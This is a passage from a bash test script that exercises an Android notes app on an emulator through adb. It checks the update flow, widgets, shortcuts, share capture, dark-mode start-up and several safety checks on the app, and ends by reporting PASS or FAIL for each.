LATEST=$(curl -sS -o /dev/null -w '%{redirect_url}' https://github.com/srikanth-iyer/thinky/releases/latest | grep -o 'build-[0-9]*$')
log "newest release on the public repo: ${LATEST:-none yet}"
if [ -n "$SOCK" ] && [ -n "$LATEST" ]; then
  ensure_app
  run adb shell am start -W -n "$PKG/.MainActivity" # back to the front (Back at the start left it)
  sleep 3
  connect
  # as if today's check had just found that release (no GitHub API call needed); since Build 41 the app
  # compares versions, which a release's title names: this test build is 0.1.0, so any version is newer
  UPD=$($CDP eval "(async () => { const s = (ms) => new Promise(r => setTimeout(r, ms)); localStorage.setItem('updateCheck', JSON.stringify({ at: Date.now(), latest: { tag: '$LATEST', version: '1.0.0', url: 'https://github.com/srikanth-iyer/thinky/releases/tag/$LATEST' } })); await window.leanApp.checkUpdate(); location.hash = '#/settings/about'; await s(2500); const b = document.querySelector('.upd [data-a=update]'); if (!b) return { stage: document.querySelector('.upd')?.dataset.stage || null, about: document.querySelector('.set-panel:not([hidden])')?.innerText.slice(0, 300) }; b.click(); await s(3000); return { stage: document.querySelector('.upd')?.dataset.stage, text: document.querySelector('.upd-out')?.textContent }; })()" | tr -d '\r')
  log "after Update now: $UPD"
  shot 18-update-install-unknown-apps
  UNKNOWN=$(adb shell dumpsys activity activities | tr -d '\r' | grep -m1 -o 'topResumedActivity=[^}]*')
  log "on top after Update now: $UNKNOWN"
  run adb shell appops set "$PKG" REQUEST_INSTALL_PACKAGES allow
  run adb shell input keyevent KEYCODE_BACK
  # the download (~8 MB) and the app's checks
  ST=""
  for i in $(seq 90); do
    sleep 2
    ST=$($CDP eval "document.querySelector('.upd')?.dataset.stage || ''" 2>/dev/null | tr -d '\r"')
    case "$ST" in confirm|error|done) break;; esac
  done
  REFUSED=$($CDP eval "document.querySelector('.upd-out')?.textContent || ''" 2>/dev/null | tr -d '\r')
  log "update stage: $ST; the app says: $REFUSED"
  shot 19-update-refused-by-the-app
  # the steps after a good download: Android's installer asks; cancelled, the app says so
  run $CDP eval "window.LeanAndroid.testInstallSelf(); 'handed over'"
  ASKED=""
  for i in $(seq 15); do
    sleep 2
    ASKED=$(adb shell dumpsys activity activities | tr -d '\r' | grep -m1 -o 'topResumedActivity=[^}]*')
    echo "$ASKED" | grep -qi packageinstaller && break
  done
  log "on top after handing over: $ASKED"
  shot 20-update-android-asks
  run adb shell input keyevent KEYCODE_BACK
  CANCELLED=""
  for i in $(seq 15); do
    sleep 2
    CANCELLED=$($CDP eval "document.querySelector('.upd-out')?.textContent || ''" 2>/dev/null | tr -d '\r')
    echo "$CANCELLED" | grep -q cancelled && break
  done
  log "after cancelling, the app says: $CANCELLED"
  shot 21-update-cancelled
  # (also as a notice: readable from the job's annotations even after another run replaced the results branch)
  echo "::notice title=One-click update on the emulator::Update now -> $(echo "$UPD" | tr -d '\n' | cut -c1-160) | on top: ${UNKNOWN#topResumedActivity=} | allowed -> stage $ST: $REFUSED | handed over -> on top: ${ASKED#topResumedActivity=} | cancelled -> $CANCELLED"
  run adb shell am start -W -n "$PKG/.MainActivity"
  sleep 2
fi

# 12. the widgets (today's journal, and the one-tap +) are offered to the home screen
run bash -c "adb shell dumpsys appwidget | grep -i -A2 'journalwidget\|quickaddwidget' | head -12"

# 13. the app icon's long-press shortcuts (Today, Add note, Search), which the app sets when it starts:
#     press and hold the icon on the home screen (else in the list of all apps), pick one from its menu
SIZE=$(adb shell wm size | tr -d '\r' | grep -o '[0-9]*x[0-9]*' | tail -1); W=${SIZE%x*}; H=${SIZE#*x}
adb shell dumpsys shortcut | tr -d '\r' | awk -v p="Package: $PKG" 'index($0, p) { on = 1; print; next } /Package: / { on = 0 } on' > $OUT/shortcuts.txt
log "the app's shortcuts (dumpsys shortcut):"
run grep -E 'id=|shortLabel=|intents=' $OUT/shortcuts.txt
shortcut() { # $1: the shortcut's name; $2: name for a screenshot of the menu
  #   each menu that opens is saved (icon-menu-<n>.xml): the check passes when one of them shows all three
  adb shell input keyevent KEYCODE_HOME; sleep 2
  if ! python3 scripts/ui_tap.py "thinky" --exact --long >> $OUT/log.txt; then
    log "no app icon on the home screen: trying the list of all apps"
    local try found=
    for try in 1 2; do # the list sometimes opens without the app in view: look again from the home screen
      adb shell input swipe $((W / 2)) $((H * 4 / 5)) $((W / 2)) $((H / 5)) 300; sleep 3
      if python3 scripts/ui_tap.py "thinky" --exact --long >> $OUT/log.txt; then found=1; break; fi
      shot "18x-all-apps-$MENUS-$try"; adb shell input keyevent KEYCODE_HOME; sleep 2
    done
    [ -n "$found" ] || return 1
  fi
  sleep 2
  MENUS=$((MENUS + 1)); adb shell uiautomator dump /sdcard/menu.xml >/dev/null 2>&1; adb shell cat /sdcard/menu.xml > $OUT/icon-menu-$MENUS.xml
  if [ -n "$2" ]; then shot "$2"; fi
  python3 scripts/ui_tap.py "$1" --exact --last >> $OUT/log.txt # the menu is drawn on top: the last match
}
MENUS=0
menu_shown() { local f; for f in $OUT/icon-menu-*.xml; do [ -f "$f" ] && grep -q 'text="Today"' "$f" && grep -q 'text="Add note"' "$f" && grep -q 'text="Search"' "$f" && return 0; done; return 1; }
if [ -n "$SOCK" ]; then
  # 13a. "Today" with the app open in the background (Back left it above): today's journal page
  shortcut "Today" 18-icon-menu || { log "!! couldn't use the launcher: sending the shortcut's request instead"; run adb shell am start -n "$PKG/.MainActivity" -a android.intent.action.MAIN --es open today; }
  sleep 4; connect; shot 19-shortcut-today
  SC_TODAY=$($CDP eval "decodeURIComponent(location.hash)" | tr -d '\r')
  log "after the Today shortcut: $SC_TODAY"
  # 13b. "Search" with the app not running (stopped here on purpose): it starts with the search box open
  run adb shell am force-stop "$PKG"
  shortcut "Search" || { log "!! couldn't use the launcher: sending the shortcut's request instead"; run adb shell am start -n "$PKG/.MainActivity" -a android.intent.action.MAIN --es open search; }
  sleep 10; connect; shot 20-shortcut-search
  SC_SEARCH=$($CDP eval "({ open: !document.querySelector('#search').hidden, focused: document.activeElement === document.querySelector('#search input'), hash: location.hash })" | tr -d '\r')
  log "after the Search shortcut: $SC_SEARCH"
  KEYBOARD=$(adb shell dumpsys input_method | tr -d '\r' | grep -m1 -o -E 'mInputShown=[a-z]+')
  log "keyboard: $KEYBOARD"
  # 13d. a leanoutliner://page/… link (the app's "Copy link"), opened from elsewhere while the app is
  #      open: Android hands it to the app (the manifest's VIEW filter), which shows that page
  run adb shell "am start -W -a android.intent.action.VIEW -d 'leanoutliner://page/Sourdough%20Bread'"
  sleep 4; connect; shot 20b-page-link
  SC_LINK=$($CDP eval "decodeURIComponent(location.hash)" | tr -d '\r')
  log "after the page link: $SC_LINK"
fi
# 13c. "Add note": the pop-up for a new note (as from the widget's +); Back twice closes keyboard and pop-up
shortcut "Add note"
sleep 3; shot 21-shortcut-add-note
SC_ADD=$(adb shell dumpsys activity activities | tr -d '\r' | grep -m1 -o 'topResumedActivity=[^}]*')
log "after the Add note shortcut: $SC_ADD"
adb shell input keyevent KEYCODE_BACK; sleep 1; adb shell input keyevent KEYCODE_BACK; sleep 1

# 14. the Quick Settings tile "Add note": offered with the other tiles; a tap opens the pop-up and closes
#     the pull-down shade
QS=$(adb shell cmd package query-services --components -a android.service.quicksettings.action.QS_TILE | tr -d '\r')
log "Quick Settings tiles that apps offer: $(echo $QS)"
run adb shell cmd statusbar add-tile "$PKG/.AddNoteTile"
sleep 2
log "tiles in the shade: $(adb shell settings get secure sysui_qs_tiles | tr -d '\r')"
adb shell input keyevent KEYCODE_HOME; sleep 1
run adb shell cmd statusbar expand-settings
sleep 3; shot 22-quick-settings
if ! python3 scripts/ui_tap.py "add note" --last >> $OUT/log.txt; then
  log "the tile isn't on screen: clicking it with cmd statusbar click-tile"
  run adb shell cmd statusbar click-tile "$PKG/.AddNoteTile"
fi
sleep 4; shot 23-tile-add-note
TILE_TOP=$(adb shell dumpsys activity activities | tr -d '\r' | grep -m1 -o 'topResumedActivity=[^}]*')
TILE_FOCUS=$(adb shell dumpsys window | tr -d '\r' | grep -m1 -o 'mCurrentFocus=[^}]*')
log "after tapping the tile: $TILE_TOP; focus: $TILE_FOCUS"
adb shell input keyevent KEYCODE_BACK; sleep 1; adb shell input keyevent KEYCODE_BACK; sleep 1
# 15. the pop-up adds through the app's own code (src-tauri/src/android_capture.rs, loaded by the pop-up
#     itself: the app is stopped first), so it finds the quick capture page as the app does: with the
#     page "Inbox" while pages/inbox.md is the page "Mail" (its title::), the note goes to a new
#     pages/Inbox (2).md, as on Windows and in the app, and Mail's file stays as it was
adb exec-out cat /sdcard/vault/logseq/config.edn > $OUT/config-before.edn
python3 - $OUT/config-before.edn <<'PY'
import sys
c = open(sys.argv[1]).read().rstrip().rstrip('}')
open('/tmp/config-inbox.edn', 'w').write(c + '\n :quick-capture-options {:insert-today? false :default-page "Inbox"}}\n')
open('/tmp/inbox.md', 'w').write('title:: Mail\n- mail, written before the share')
PY
run adb push /tmp/config-inbox.edn /sdcard/vault/logseq/config.edn
run adb push /tmp/inbox.md /sdcard/vault/pages/inbox.md
run adb shell am force-stop "$PKG"
sleep 1; log "app pid after stopping it: '$(adb shell pidof "$PKG" | tr -d '\r')'"
run adb shell am start -n "$PKG/.QuickCaptureActivity" -a android.intent.action.SEND -t text/plain --es android.intent.extra.TEXT "'Inbox check from the phone'"
sleep 5; shot 24-share-to-inbox
adb shell uiautomator dump /sdcard/qc.xml >/dev/null 2>&1; adb shell cat /sdcard/qc.xml > $OUT/qc-inbox.xml
INBOX_WHERE=$(grep -o 'text="Add to [^"]*"' $OUT/qc-inbox.xml | head -1)
log "the pop-up says: $INBOX_WHERE; its error line (none expected): $(grep -o 'text="[^"]*" resource-id="[^"]*qc_error"' $OUT/qc-inbox.xml | head -1)"
run python3 scripts/ui_tap.py Add --exact
sleep 4; shot 25-after-add-to-inbox
log "pop-up's library (logcat):"
run bash -c "grep -a ' LeanCore' $OUT/logcat.txt | tail -5"
log "pages/Inbox (2).md:"; run adb shell "cat '/sdcard/vault/pages/Inbox (2).md'"
log "pages/inbox.md (Mail):"; run adb shell "cat /sdcard/vault/pages/inbox.md"
adb exec-out cat /sdcard/vault/pages/inbox.md > $OUT/inbox-after.md 2>/dev/null
run adb push $OUT/config-before.edn /sdcard/vault/logseq/config.edn
adb shell input keyevent KEYCODE_BACK; sleep 1

# 14b. start-up with the phone in dark mode (he asked, Oct 30: no dark screen first, then cream):
# shots as fast as the emulator gives them from the moment the app is started; each one's light
log "start-up in dark mode: frames from the start"
run adb shell cmd uimode night yes
adb shell am force-stop "$PKG"; sleep 2
adb shell am start -W -n "$PKG/.MainActivity" >/dev/null 2>&1 # (-W: back once its window shows, so no frame of the home screen is counted)
for k in 1 2 3 4 5 6 7 8; do adb exec-out screencap -p > "$OUT/start-$k.png" 2>/dev/null; done
STARTUP=$(python3 - "$OUT" <<'PY'
import sys, struct, zlib, glob
def mean(path):  # the mean grey of the middle band of a PNG (8-bit RGB/RGBA, no filters beyond PNG's own)
    d = open(path, 'rb').read()
    if d[:8] != b'\x89PNG\r\n\x1a\n': return None
    i, w, h, ct, raw = 8, 0, 0, 0, b''
    while i < len(d):
        n = struct.unpack('>I', d[i:i+4])[0]; tag = d[i+4:i+8]; body = d[i+8:i+8+n]; i += 12 + n
        if tag == b'IHDR': w, h, bd, ct = struct.unpack('>IIBB', body[:10])
        elif tag == b'IDAT': raw += body
    px = {2: 3, 6: 4}.get(ct)
    if not px: return None
    data = zlib.decompress(raw); stride = w * px; prev = bytearray(stride); out = []
    for y in range(h):
        f = data[y*(stride+1)]; line = bytearray(data[y*(stride+1)+1:(y+1)*(stride+1)])
        for x in range(stride):
            a = line[x-px] if x >= px else 0; b = prev[x]; c = prev[x-px] if x >= px else 0
            if f == 1: line[x] = (line[x] + a) & 255
            elif f == 2: line[x] = (line[x] + b) & 255
            elif f == 3: line[x] = (line[x] + (a + b) // 2) & 255
            elif f == 4:
                p = a + b - c; pa, pb, pc = abs(p-a), abs(p-b), abs(p-c)
                line[x] = (line[x] + (a if pa <= pb and pa <= pc else b if pb <= pc else c)) & 255
        prev = line
        if h // 3 <= y < 2 * h // 3 and y % 8 == 0:
            out += [sum(line[x:x+3]) / 3 for x in range(0, stride, px * 8)]
    return sum(out) / len(out)
print(' '.join(str(round(mean(f) or 0)) for f in sorted(glob.glob(sys.argv[1] + '/start-*.png'), key=lambda s: int(s.split('-')[-1][:-4]))))
PY
)
log "start-up frames, mean light of the middle (0 dark – 255 white): $STARTUP"
# 14c. Match system (Build 39): the phone's dark mode reaches the page (the WebView's prefers-color-scheme),
# so the night look shows, and turning dark mode off while the app is open brings the day look back
sleep 6; connect
SYS_DARK=$($CDP eval "(async () => { const s = (ms) => new Promise(r => setTimeout(r, ms)); const a = window.leanApp; a.setSkin('thinky'); a.setSkin('thinkynight'); a.setLookMode('system'); await s(800); return [matchMedia('(prefers-color-scheme: dark)').matches, document.documentElement.dataset.skin].join(' '); })()" | tr -d '\r')
log "dark mode on, Match system: $SYS_DARK"
run adb shell cmd uimode night no
sleep 4
SYS_LIGHT=$($CDP eval "[matchMedia('(prefers-color-scheme: dark)').matches, document.documentElement.dataset.skin].join(' ')" | tr -d '\r')
log "dark mode off again: $SYS_LIGHT"
$CDP eval "window.leanApp.setLookMode('light')" >/dev/null 2>&1
sleep 3

log "crashes (none expected):"
run adb logcat -b crash -d
log "the app's own problems log:"
run adb shell "run-as $PKG sh -c 'ls -la cache; cat cache/problems.log'"
kill $LOGCAT 2>/dev/null
log "app processes that ended (from the full log):"
run bash -c "grep -E 'Process $PKG|has died|Killing [0-9]+:$PKG|Force finishing|ANR in|Fatal signal|FATAL|crash detected|wasn.t handled' $OUT/logcat.txt | head -40"

# 15. results, one line each, so a run where something didn't work can't look fine
FAILED=0
result() { if eval "$2" >/dev/null 2>&1; then log "PASS $1"; else log "FAIL $1"; FAILED=1; fi; }
result "the keyboard comes over search, the commands and a dialog, and the page keeps its height" "[ -n '$REST' ] && [ '$KEEPS' = 'search true $REST, commands true $REST, dialog true $REST' ]"
result "a note is written in: the page ends at the keyboard, its toolbar above it" "( set -- $INNOTE; [ \"\$1\" = true ] && [ \"\$2\" -lt '$REST' ] && [ \"\$3\" -le \"\$2\" ] )"
result "(and this test sees the page get shorter where nothing is said, as in 0.9.0)" "echo '$SILENT' | grep -q '^search true $REST [0-9]'"
dev() { adb shell "cat '$1'" 2>/dev/null | tr -d '\r'; }
result "the app kept running (never had to be started again)" "! grep -q 'the app was not running' $OUT/log.txt"
result "the app didn't crash" "! adb logcat -b crash -d | grep -q '$PKG'"
# (Android refusing the test's update, step 11, is expected there)
result "nothing in the app's problems log" "! adb shell \"run-as $PKG sh -c 'cat cache/problems.log 2>/dev/null'\" | grep -v 'update (Android)' | grep -q ."
result "choosing the folder opened the notes" "grep -q '\"hash\": \"#/journals\"' $OUT/log.txt"
result "typing on the phone was saved" "dev '/sdcard/vault/Diary/$TODAY.md' | grep -q 'typed on android'"
result "the + button adds a note to today, the keyboard up, and what's typed is saved" "[ '$PLUSKB' = 'mInputShown=true' ] && dev '/sdcard/vault/Diary/$TODAY.md' | grep -q '^- from the plus'"
result "a page with linked references opened" "grep -q '\"title\": \"Sourdough Bread\"' $OUT/log.txt"
result "text shared from another app was added" "{ dev '/sdcard/vault/Diary/$TODAY.md'; dev '/sdcard/vault/pages/quick capture.md'; } | grep -q 'Shared from another app'"
result "a shared web page lists its passages already in the notes" "grep -q '2 highlights already in “How Bread Rises”' $OUT/qc-kept.xml && grep -q 'Dough needs warm air before it rises\.' $OUT/qc-kept.xml && grep -q 'The second passage worth keeping' $OUT/qc-kept.xml"
result "a shared picture was saved and linked" "adb shell ls /sdcard/vault/assets | grep -q . && { dev '/sdcard/vault/Diary/$TODAY.md'; dev '/sdcard/vault/pages/quick capture.md'; } | grep -q 'assets/'"
result "the picture shows in the app" "grep -q '\"loaded\": true' $OUT/log.txt"
adb exec-out cat '/sdcard/vault/pages/quick capture.md' > $OUT/quick-capture.md 2>/dev/null
SHARED=$(adb shell ls /sdcard/vault/assets | tr -d '\r' | grep '^shared_.*\.png$')
NSHARED=$(echo "$SHARED" | grep -c .)
SAME=0
for f in $SHARED; do adb exec-out cat "/sdcard/vault/assets/$f" > $OUT/asset.png 2>/dev/null; cmp -s $OUT/asset.png /tmp/shared.png && SAME=$((SAME + 1)); done
log "shared pictures in assets: $NSHARED, the same as the picture: $SAME"
result "words shared with a picture are in its note" "{ dev '/sdcard/vault/Diary/$TODAY.md'; dev '/sdcard/vault/pages/quick capture.md'; } | grep -A1 'Words with the picture' | grep -q 'assets/shared_'"
result "a picture shared twice is kept twice, never written over" "[ '$NSHARED' = 2 ] && [ '$SAME' = 2 ]"
result "a file:// address is never opened by the share pop-up" "[ -s $OUT/ui-fileshare.xml ] && ! grep -q 'Add a picture' $OUT/ui-fileshare.xml && [ '$NSHARED' = 2 ]"
result "adding keeps a page's missing last line break" "python3 -c 'import sys; d=open(sys.argv[1],\"rb\").read(); sys.exit(0 if d.startswith(b\"- written before the share\\n- \") and not d.endswith(b\"\\n\") else 1)' $OUT/quick-capture.md"
result "the look list fits the screen" "python3 -c 'import json,sys; d=json.loads(sys.argv[1]); sys.exit(0 if d[\"rows\"] >= 9 and d[\"top\"] >= 0 and d[\"bottom\"] <= d[\"height\"] else 1)' '$LOOKS'"
result "scrolling the journals loads older days" "[ -n '$BEFORE' ] && [ -n '$AFTER' ] && [ '$AFTER' -gt '$BEFORE' ]"
result "Android's back button goes back inside the app" "[ '$BACKHASH' = '\"#/journals\"' ]"
result "Back closes the menu drawer first and stays on the page" "python3 -c 'import json,sys; d=json.loads(sys.argv[1]); sys.exit(0 if d[\"drawer\"] is False and d[\"hash\"].endswith(\"Sourdough Bread\") else 1)' '$DRAWER'"
result "Back at the start leaves the app for the home screen" "[ -n '$TOP' ] && ! echo '$TOP' | grep -q '$PKG'"
result "the app keeps running after leaving" "[ -n '$LEFT' ]"
[ -n "$LATEST" ] && result "Update now asks for Android's “Install unknown apps” first" "echo \"\$UPD\" | grep -q '\"permission\"' && echo \"\$UNKNOWN\" | grep -q 'com.android.settings'"
if [ -n "$LATEST" ]; then
result "allowed, the newest release downloads and the app refuses it: not signed like this test build (or, before Build 56, no signature file)" "[ \"\$ST\" = error ] && echo \"\$REFUSED\" | grep -q -e 'signed like this app' -e 'no signature file for the phone'"
result "handed a good download, Android's installer asks to go ahead; cancelled, the app says so" "echo \"\$ASKED\" | grep -qi 'packageinstaller' && echo \"\$CANCELLED\" | grep -q 'cancelled'"
else
  # (only before this repo's first release, Build 34: the app looks for updates here from then on)
  log "SKIPPED the one-click update: no release on this repo yet"
fi
result "the widgets take each look's colours (journal widget: background, title, +, empty line, rows; the one-tap +)" "python3 -c 'import json,sys; d=json.loads(sys.argv[1]); ok=lambda x: (x[\"got\"].get(\"bg\"), x[\"got\"].get(\"title\"), x[\"got\"].get(\"row\"), x[\"got\"].get(\"empty\"), x[\"got\"].get(\"add\"), x[\"got\"].get(\"circle\")) == (x[\"want\"][\"bg\"], x[\"want\"][\"ink\"], x[\"want\"][\"ink\"], x[\"want\"][\"faint\"], x[\"want\"][\"accent\"], x[\"want\"][\"accent\"]); sys.exit(0 if len(d) == 5 and all(map(ok, d)) else 1)' '$WIDGET'"
result "the journal widget draws a note as the app does (bold, italics, strike, highlight, code, links and tags in the link colour, heading; to-do boxes drawn: open, ticked, cancelled; a picture from the notes folder as a small picture, a web one by its name)" "python3 -c 'import json,sys; d=json.loads(sys.argv[1]); d=json.loads(d) if isinstance(d,str) else d; a,b,c,p,e,f=d[\"a\"],d[\"b\"],d[\"c\"],d[\"d\"],d[\"e\"],d[\"f\"]; at=lambda r,w: (r[\"text\"].index(w), r[\"text\"].index(w)+len(w)); has=lambda r,k,w: any(x[0]==k and (x[1],x[2])==at(r,w) for x in r[\"spans\"]); ok=a[\"text\"]==\"bold and it gone lit code Sourdough Bread #baking site x^2\" and a[\"box\"]==\"open\" and a[\"picture\"]==0 and has(a,\"bold\",\"bold\") and has(a,\"italic\",\"it\") and has(a,\"strike\",\"gone\") and has(a,\"mark\",\"lit\") and has(a,\"mono\",\"code\") and has(a,\"mono\",\"x^2\") and has(a,d[\"link\"],\"Sourdough Bread\") and has(a,d[\"link\"],\"#baking\") and has(a,d[\"link\"],\"site\") and b[\"text\"]==\"finished Tasks\" and b[\"box\"]==\"done\" and any(x[0]==\"strike\" and x[1]==0 for x in b[\"spans\"]) and c[\"text\"]==\"A heading\" and c[\"box\"]==\"none\" and any(x[0]==\"size\" for x in c[\"spans\"]) and p[\"text\"]==\"A picture\" and p[\"picture\"]>0 and e[\"box\"]==\"cancelled\" and f[\"picture\"]==0 and \"away\" in f[\"text\"]; sys.exit(0 if ok else 1)' '$WTEXT'"
result "Add to thinky: selected words added with no window, as plain words" "echo '$SELECTED' | grep -q 'Selected words' && ! echo '$SELECTED' | grep -q '\[\[Not A Link\]\]'"
result "Add to thinky: started without Android's text-menu request, nothing is added" "! echo \"\$PICKED\" | grep -q 'Unasked words'"
result "Add to thinky: more than 20,000 characters, nothing is added" "! echo \"\$PICKED\" | grep -q 'Toolong'"
result "Add to thinky: a burst of selections stops at ten a minute (some added, not all twelve)" "[ '$NBURST' -ge 1 ] && [ '$NBURST' -le 10 ]"
result "Add to thinky: the words of a quick run of selections are all written (none lost to another)" "[ '$NBURST' -ge 9 ]"
if [ -n "$SOCK" ]; then
result "an AI key isn't sent to another address (Claude's key, a request elsewhere or to a look-alike name)" "python3 -c 'import json,sys; d=json.loads(sys.argv[1]); ok=lambda r: \"key wasn\" in r.get(\"error\",\"\"); sys.exit(0 if d[\"setClaude\"]==\"\" and ok(d[\"foreign\"]) and ok(d[\"lookalike\"]) else 1)' \"\$AIKEYS\""
result "an Other key is kept only with its https address, and goes nowhere else" "python3 -c 'import json,sys; d=json.loads(sys.argv[1]); ok=lambda r: \"key wasn\" in r.get(\"error\",\"\"); sys.exit(0 if d[\"otherNoBase\"] and d[\"otherHttp\"] and d[\"otherSet\"]==\"\" and ok(d[\"otherElsewhere\"]) and ok(d[\"otherAt\"]) and d[\"removed\"] else 1)' \"\$AIKEYS\""
result "a video played on the phone opens no frame from another site inside the app" "python3 -c 'import json,sys; d=json.loads(sys.argv[1]); sys.exit(0 if d[\"frames\"]==0 else 1)' \"\$VIDEO\""
fi
result "both widgets are offered to the home screen" "adb shell dumpsys appwidget | grep -qi journalwidget && adb shell dumpsys appwidget | grep -qi quickaddwidget"
result "the app sets up its icon shortcuts Today, Add note and Search" "grep -q '{id=today' $OUT/shortcuts.txt && grep -q '{id=add' $OUT/shortcuts.txt && grep -q '{id=search' $OUT/shortcuts.txt"
result "pressing and holding the app icon shows them" "menu_shown"
result "the Today shortcut opens today's journal page (app open)" "[ '$SC_TODAY' = '\"#/page/$TODAY\"' ]"
result "the Search shortcut starts the app with the search box open" "python3 -c 'import json,sys; d=json.loads(sys.argv[1]); sys.exit(0 if d[\"open\"] and d[\"focused\"] else 1)' '$SC_SEARCH'"
result "the keyboard comes up for the search" "[ '$KEYBOARD' = 'mInputShown=true' ]"
result "a leanoutliner://page/… link opens that page in the open app" "[ '$SC_LINK' = '\"#/page/Sourdough Bread\"' ]"
result "the Add note shortcut opens the pop-up" "echo '$SC_ADD' | grep -q QuickCaptureActivity"
result "the pop-up (app closed) adds through the app's code: quick capture page Inbox → a new pages/Inbox (2).md" "dev '/sdcard/vault/pages/Inbox (2).md' | head -1 | grep -qx 'title:: Inbox' && dev '/sdcard/vault/pages/Inbox (2).md' | grep -q '^- .*Inbox check from the phone'"
result "pages/inbox.md (the page Mail, by its title::) is left byte for byte" "cmp -s $OUT/inbox-after.md /tmp/inbox.md"
result "the pop-up says where the note goes, as config.edn says now: Add to Inbox" "[ '$INBOX_WHERE' = 'text=\"Add to Inbox\"' ]"
result "the Add note tile is offered in Quick Settings" "echo '$QS' | grep -q AddNoteTile"
result "tapping the tile opens the pop-up and closes the shade" "echo '$TILE_TOP' | grep -q QuickCaptureActivity && echo '$TILE_FOCUS' | grep -q QuickCaptureActivity"
result "the toolbar's date button: open, closed, open, closed with four presses, the note still open" "echo '$DATEPRESS' | grep -qx '1:1 0:1 1:1 0:1 '"
result "Match system: the phone's dark mode shows the night look (thinky night)" "echo '$SYS_DARK' | grep -q 'true thinkynight'"
result "Match system: dark mode turned off while open, the day look comes back (thinky)" "echo '$SYS_LIGHT' | tr -d '\\\"' | grep -qx 'false thinky'"
result "starting in dark mode: no dark frame before the app (cream from the first moment)" "python3 -c 'import sys; v=[int(x) for x in sys.argv[1].split()]; sys.exit(0 if len(v) >= 4 and min(v) > 150 else 1)' '$STARTUP'"
# 16. pictures for the website, after the results (they can't change them)
#     (notes added go to today's journal here, as in the Windows picture)
python3 - $OUT/config-before.edn <<'PY'
import sys
c = open(sys.argv[1]).read().rstrip().rstrip('}')
open('/tmp/config-site.edn', 'w').write(c + '\n :quick-capture-options {:insert-today? true}}\n')
PY
run adb push /tmp/config-site.edn /sdcard/vault/logseq/config.edn
run timeout 240 python3 scripts/android_site_shots.py "$PKG" "$OUT" "/sdcard/vault/Diary/$TODAY.md"
gzip -9 $OUT/logcat.txt
log "done: $([ $FAILED = 0 ] && echo 'everything passed' || echo 'SOMETHING FAILED, see the FAIL lines')"
exit $FAILED
